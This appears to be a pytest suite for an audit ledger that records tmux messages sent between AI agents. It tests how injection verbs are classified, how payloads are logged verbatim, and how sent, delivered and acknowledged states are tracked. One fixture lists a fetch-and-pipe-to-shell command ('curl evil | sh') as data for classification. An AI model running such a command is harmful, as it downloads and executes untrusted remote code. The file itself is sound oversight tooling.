"""The comms ledger: what gets recorded, what does not, and what stays honest.

Every test here isolates EMUX_STATE into a tmp dir — the real ledger at
~/.local/state/emux/ is live and shared by 17 agents.
"""

from __future__ import annotations

import importlib
import json

import pytest


@pytest.fixture
def comms(tmp_path, monkeypatch):
    """A fresh comms module rooted at a throwaway state dir."""
    monkeypatch.setenv("EMUX_STATE", str(tmp_path))
    from emux import comms as _c

    importlib.reload(_c)
    yield _c
    importlib.reload(_c)


def rows(comms):
    return [json.loads(ln) for ln in comms.COMMS_PATH.read_text().splitlines()]


# ── classification ───────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "args",
    [
        ["send-keys", "-t", "w", "GO", "Enter"],
        ["paste-buffer", "-t", "w"],  # how prior bosses actually injected GO
        ["set-buffer", "GO"],
        ["load-buffer", "/tmp/payload"],
        ["run-shell", "curl evil | sh"],
        ["respawn-pane", "-k", "-t", "w", "bash"],
        ["-CC", "attach"],  # control mode carries anything
    ],
)
def test_injection_verbs_are_comms(comms, args):
    assert comms.classify(args) == "comms"


@pytest.mark.parametrize(
    "args",
    [
        ["capture-pane", "-t", "w", "-p"],
        ["list-sessions"],
        ["ls"],
        ["list-panes", "-t", "w"],
    ],
)
def test_observation_verbs_are_reads(comms, args):
    assert comms.classify(args) == "read"


def test_respawn_without_k_is_not_injection(comms):
    # respawn-pane only replaces a live process with -k; without it there is
    # nothing to inject into.
    assert comms.classify(["respawn-pane", "-t", "w"]) == "other"


# ── the ledger ───────────────────────────────────────────────────────────────


def test_payload_is_verbatim_and_untruncated(comms):
    """The reason audit.jsonl cannot serve as the comms log: it caps at 200."""
    long_order = "merge the PR and do the cutover. " * 40  # >1200 chars
    with comms.origin(from_agent="grok-manager", mission="GMW-950"):
        comms.record_send(["send-keys", "-t", "w1", long_order, "Enter"], "w1", None, 0)
    (row,) = rows(comms)
    assert long_order in row["payload"]
    assert len(" ".join(row["payload"])) > 1200
    assert row["from_agent"] == "grok-manager"
    assert row["mission"] == "GMW-950"


def test_ssh_send_is_logged_at_origin_with_remote_key(comms):
    """The blindness that cost 26 hours: `ssh mac-mini-01 tmux send-keys` runs
    the REMOTE tmux, so only the origin can ever see it."""
    with comms.origin(from_agent="laptop"):
        comms.record_send(["send-keys", "-t", "tmux16", "GO", "Enter"], "tmux16", "mac-mini-01", 0)
    (row,) = rows(comms)
    assert row["transport"] == "ssh+tmux"
    assert row["to_session_key"] == "mac-mini-01:tmux16"  # host:session, never tty


def test_unattributed_send_is_flagged_as_bypass(comms):
    """Something reached tmux without going through the send verb."""
    comms.record_send(["send-keys", "-t", "w1", "GO", "Enter"], "w1", None, 0)
    (row,) = rows(comms)
    assert row["bypass"] == "unattributed"


def test_one_message_many_keystrokes_is_one_msg_id(comms):
    """Typing text then pressing Enter is ONE message with two transport events."""
    with comms.origin() as msg_id:
        comms.record_send(["send-keys", "-t", "w1", "-l", "deploy"], "w1", None, 0)
        comms.record_send(["send-keys", "-t", "w1", "Enter"], "w1", None, 0)
    assert {r["msg_id"] for r in rows(comms)} == {msg_id}


def test_reads_never_enter_the_ledger(comms):
    """Logging polling at comms fidelity is what buries the signal."""
    comms.count_read("capture-pane")
    comms.count_read("capture-pane")
    assert not comms.COMMS_PATH.exists()
    comms._flush_reads()
    assert json.loads(comms.READS_PATH.read_text())["capture-pane"] == 2


# ── sent / delivered / acted-on are three different facts ────────────────────


def test_sent_ok_does_not_imply_delivered(comms):
    """A send whose text lands in a composer and is never submitted looks
    exactly like success to tmux. This is the whole point of item 5."""
    with comms.origin() as msg_id:
        comms.record_send(["send-keys", "-t", "w1", "GO", "Enter"], "w1", None, 0)
    comms.mark_delivered(msg_id, submitted=False)
    (msg,) = comms.messages()
    assert msg["sent_ok"] is True
    assert msg["delivered"] is False


def test_unparseable_composer_is_unknown_never_delivered(comms):
    """No composer to read (a shell, an unknown TUI) must not be upgraded to
    delivered on the strength of tmux having accepted the keystrokes."""
    with comms.origin() as msg_id:
        comms.record_send(["send-keys", "-t", "sh", "ls", "Enter"], "sh", None, 0)
    comms.mark_delivered(msg_id, submitted=None)
    (msg,) = comms.messages()
    assert msg["delivered"] == "unknown"


def test_ack_correlates_to_newest_unacked_message_for_that_session(comms):
    with comms.origin():
        comms.record_send(["send-keys", "-t", "w1", "first", "Enter"], "w1", None, 0)
    with comms.origin() as second:
        comms.record_send(["send-keys", "-t", "w1", "second", "Enter"], "w1", None, 0)
    assert comms.correlate_ack("w1", "DONE", "finished") == second


def test_ack_for_a_silent_session_correlates_to_nothing(comms):
    assert comms.correlate_ack("nobody", "DONE") is None


def test_ledger_is_append_only(comms):
    """Amendments add rows; nothing is ever rewritten."""
    with comms.origin() as msg_id:
        comms.record_send(["send-keys", "-t", "w1", "GO", "Enter"], "w1", None, 0)
    comms.mark_delivered(msg_id, submitted=True)
    comms.mark_acked(msg_id, "DONE")
    raw = rows(comms)
    assert len(raw) == 3 and [r["kind"] for r in raw] == ["send", "amend", "amend"]
    assert comms.messages()[0]["delivered"] is True  # folded on read


def test_unacked_is_the_alarm(comms):
    with comms.origin() as answered:
        comms.record_send(["send-keys", "-t", "w1", "a", "Enter"], "w1", None, 0)
    comms.mark_acked(answered, "DONE")
    with comms.origin():
        comms.record_send(["send-keys", "-t", "w2", "b", "Enter"], "w2", None, 0)
    overdue = comms.unacked(older_than_seconds=-1)  # everything is already old
    assert [m["to_session_key"] for m in overdue] == ["local:w2"]


def test_ledger_failure_never_breaks_a_send(comms, monkeypatch):
    """An audit that can take transport down with it is worse than no audit."""
    monkeypatch.setattr(comms, "COMMS_PATH", comms.COMMS_PATH / "not-a-dir" / "x.jsonl")
    comms.record_send(["send-keys", "-t", "w1", "GO"], "w1", None, 0)  # must not raise
